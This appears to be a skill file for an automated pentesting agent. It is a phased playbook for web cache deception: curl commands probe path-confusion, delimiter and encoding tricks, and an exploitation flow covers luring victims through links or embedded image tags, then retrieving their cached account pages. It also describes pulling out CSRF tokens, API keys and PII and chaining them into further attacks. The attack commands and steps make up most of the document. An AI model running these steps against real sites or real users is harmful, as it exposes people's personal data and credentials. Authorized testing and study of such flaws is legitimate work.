# Web Cache Deception

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=web-cache-deception&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

Web Cache Deception (WCD) tricks a caching layer into storing an authenticated user's
sensitive response under a URL the attacker can later retrieve unauthenticated. Unlike
web cache poisoning (which poisons what EVERYONE sees), WCD targets a SPECIFIC victim's
data — the cache serves the victim's authenticated page content to the attacker.

The core mechanism: the attacker crafts a URL that:
1. The **origin server** interprets as a dynamic, authenticated page (e.g., `/my-account`)
2. The **cache** interprets as a static, cacheable resource (e.g., `/my-account/style.css`)

This discrepancy between origin path resolution and cache path interpretation is the vulnerability.

## When to Use

- Application sits behind a CDN or reverse proxy cache (Cloudflare, Akamai, Varnish, Nginx, Fastly, AWS CloudFront)
- Authenticated pages return sensitive data (profile, account, dashboard, settings)
- Application uses path-based routing that ignores trailing path segments
- Cache headers show caching behavior (`X-Cache`, `Age`, `CF-Cache-Status`, `X-Varnish`)

## Phase 1 — Detect Caching Infrastructure

```bash
# Check for cache indicators in response headers
curl -sI "$TARGET/account" -H "Cookie: session=$VICTIM_SESSION" | \
  grep -iE "x-cache|cf-cache-status|age:|x-varnish|x-proxy-cache|x-fastly|via:"

# Common cache indicator headers:
# X-Cache: HIT / MISS
# CF-Cache-Status: HIT / MISS / DYNAMIC
# Age: <seconds>
# X-Varnish: <id> <id>  (two IDs = cache hit)
# Via: 1.1 varnish

# Confirm dynamic page is not cached by default
curl -sI "$TARGET/my-account" -H "Cookie: session=$VICTIM_SESSION" | grep -iE "cache-control|x-cache"
# Expected: Cache-Control: no-store / no-cache / private  AND  X-Cache: MISS
```

## Phase 2 — Classic Path Confusion (Original Omer Gil Technique)

```bash
# The original WCD attack: append a static-looking extension to a dynamic URL
# Step 1: Victim visits (or is tricked into visiting):
curl -s "$TARGET/my-account/nonexistent.css" \
  -H "Cookie: session=$VICTIM_SESSION" -sI | grep -iE "x-cache|age:|content-type"

# If the origin serves /my-account content (ignoring /nonexistent.css)
# AND the cache stores it because it sees a .css extension → WCD confirmed

# Step 2: Attacker retrieves the cached response (no auth):
curl -s "$TARGET/my-account/nonexistent.css"
# If this returns the victim's account page → CRITICAL

# Try various static extensions:
for ext in css js png jpg gif ico svg woff woff2 ttf pdf; do
  echo "=== .$ext ==="
  curl -sI "$TARGET/my-account/test.$ext" -H "Cookie: session=$VICTIM_SESSION" | \
    grep -iE "x-cache|age:|content-type|http/"
done
```

## Phase 3 — Path Parameter / Delimiter Confusion

```bash
# Many frameworks ignore path parameters after semicolons, but caches don't
# Ruby/Java/Spring: /my-account;test.css → origin serves /my-account, cache caches as .css
curl -sI "$TARGET/my-account;test.css" -H "Cookie: session=$VICTIM_SESSION" | \
  grep -iE "x-cache|content-type"

# Encoded delimiters
curl -sI "$TARGET/my-account%3Btest.css" -H "Cookie: session=$VICTIM_SESSION"  # %3B = ;
curl -sI "$TARGET/my-account%23test.css" -H "Cookie: session=$VICTIM_SESSION"  # %23 = #
curl -sI "$TARGET/my-account%3Ftest.css" -H "Cookie: session=$VICTIM_SESSION"  # %3F = ?
curl -sI "$TARGET/my-account%00test.css" -H "Cookie: session=$VICTIM_SESSION"  # null byte

# Dot segment normalization
curl -sI "$TARGET/static/../my-account" -H "Cookie: session=$VICTIM_SESSION"
# Origin may normalize to /my-account; cache may cache under /static/../my-account
```

## Phase 4 — Path Normalization Discrepancies

```bash
# Different servers normalize paths differently:
# Origin: /my-account/./profile → /my-account/profile (normalized)
# Cache:  /my-account/./profile → treated as unique path (cached separately)

# Trailing dot
curl -sI "$TARGET/my-account." -H "Cookie: session=$VICTIM_SESSION"

# Double slashes
curl -sI "$TARGET//my-account" -H "Cookie: session=$VICTIM_SESSION"

# Case sensitivity (some caches are case-insensitive, origins are case-sensitive)
curl -sI "$TARGET/My-Account" -H "Cookie: session=$VICTIM_SESSION"

# URL encoding of path characters
curl -sI "$TARGET/%6D%79-%61%63%63%6F%75%6E%74" -H "Cookie: session=$VICTIM_SESSION"
# %6D%79-%61%63%63%6F%75%6E%74 = my-account URL-encoded
```

## Phase 5 — Advanced Techniques (PortSwigger Research)

### Static Directory Prefix
```bash
# Some caches only cache paths starting with specific directories
# /static/, /assets/, /resources/, /media/, etc.
# If the origin follows these paths regardless:
curl -s "$TARGET/static/..%2Fmy-account" -H "Cookie: session=$VICTIM_SESSION"
# Origin decodes %2F → resolves to /my-account
# Cache sees /static/..%2Fmy-account → caches it under a /static/ prefix
```

### Cache Key Normalization vs Origin
```bash
# Cache normalizes the URL for key computation differently than origin
# Test: Uppercase encoding that cache normalizes but origin doesn't
curl -sI "$TARGET/my-account%2F" -H "Cookie: session=$VICTIM_SESSION"   # trailing encoded slash
curl -sI "$TARGET/my-account/" -H "Cookie: session=$VICTIM_SESSION"     # trailing real slash
# If both map to same cache key but origin returns /my-account content → deception possible
```

### Exploiting Vary Header Gaps
```bash
# If the cache doesn't honor the Vary header correctly,
# a request with different Cookie can retrieve a cached authenticated response
curl -s "$TARGET/my-account" -H "Cookie: session=$VICTIM_SESSION" > /dev/null
curl -s "$TARGET/my-account"  # No cookie — does this return victim's data?
```

## Phase 6 — Exploitation Flow

```
1. Identify a dynamic authenticated page with sensitive data:
   GET /my-account → returns email, name, CSRF token, API key, etc.

2. Find a cache deception vector:
   GET /my-account/x.css → origin serves /my-account, cache stores it

3. Craft the deception URL:
   https://target.com/my-account/x.css

4. Trick the victim into visiting the URL:
   - Send link via email, chat, social media
   - Embed as <img src="..."> or <link href="..."> in attacker page
   - Redirect from an open redirect on the target

5. Retrieve the cached response:
   curl -s "https://target.com/my-account/x.css"
   → Returns victim's authenticated account page with PII/tokens

6. Extract sensitive data:
   - CSRF tokens → chain with CSRF attacks
   - API keys → direct API access
   - PII → privacy violation
   - Session tokens (rare, but devastating if present)
```

## Phase 7 — Validation

```bash
# FULL VALIDATION through recording proxy:

# Step 1: As victim — visit the deception URL (primes cache)
curl -s "$TARGET/my-account/cachebust123.css" \
  -H "Cookie: session=$VICTIM_SESSION" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -o /tmp/victim_response.html

# Step 2: As attacker — retrieve from cache (no auth cookie)
sleep 2
curl -s "$TARGET/my-account/cachebust123.css" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -o /tmp/attacker_response.html

# Step 3: Compare — attacker should see victim's data
diff /tmp/victim_response.html /tmp/attacker_response.html
# If identical (or attacker has victim's PII/tokens) → WCD confirmed

# Step 4: Verify sensitive data present
grep -iE "email|api.key|csrf|token|name|address|phone" /tmp/attacker_response.html
```

### Evidence Requirements
- Victim request through proxy showing authenticated response cached
- Attacker request (unauthenticated) through proxy showing same data returned from cache
- Cache headers proving the response was served from cache (`X-Cache: HIT`, `Age: >0`)
- Sensitive data visible in the attacker's response (PII, tokens, API keys)

## Severity Classification

| Finding | Severity |
|---|---|
| Cache deception exposes CSRF token → chain to state-changing action | High |
| Cache deception exposes PII (email, name, address, phone) | High |
| Cache deception exposes API keys or session tokens | Critical |
| Cache deception exposes financial data (balance, transactions) | Critical |
| Cache deception on non-sensitive page (public profile) | Low |
| Path confusion detected but no sensitive data in cached response | Informational |

## Relationship to Web Cache Poisoning

| | Cache Poisoning | Cache Deception |
|---|---|---|
| **Who is affected?** | All users (mass attack) | One targeted victim |
| **Who primes the cache?** | The attacker | The victim |
| **What is cached?** | Attacker's payload | Victim's authentic data |
| **Goal** | Serve malicious content to everyone | Steal one victim's sensitive data |
| **Skill** | `web-cache-poisoning` | `web-cache-deception` (this skill) |

## References

- PortSwigger Web Security Academy: Web Cache Deception labs
- Omer Gil: Web Cache Deception Attack (2017, original research)
- PortSwigger Research: Gotta Cache 'em All (2023, advanced techniques)
- James Kettle: Practical Web Cache Poisoning (2018, related cache research)
- Seyed Ali Mirheidari et al.: Web Cache Deception Escalates! (USENIX 2022)

## Handoff

After confirming web cache deception:
- If CSRF token stolen → chain with `csrf` to demonstrate state-changing impact
- If API key stolen → demonstrate direct API access
- If PII exposed → document data types for severity
- Distinct from `web-cache-poisoning` — do not conflate the two
- Run `triage-validation` on the finding
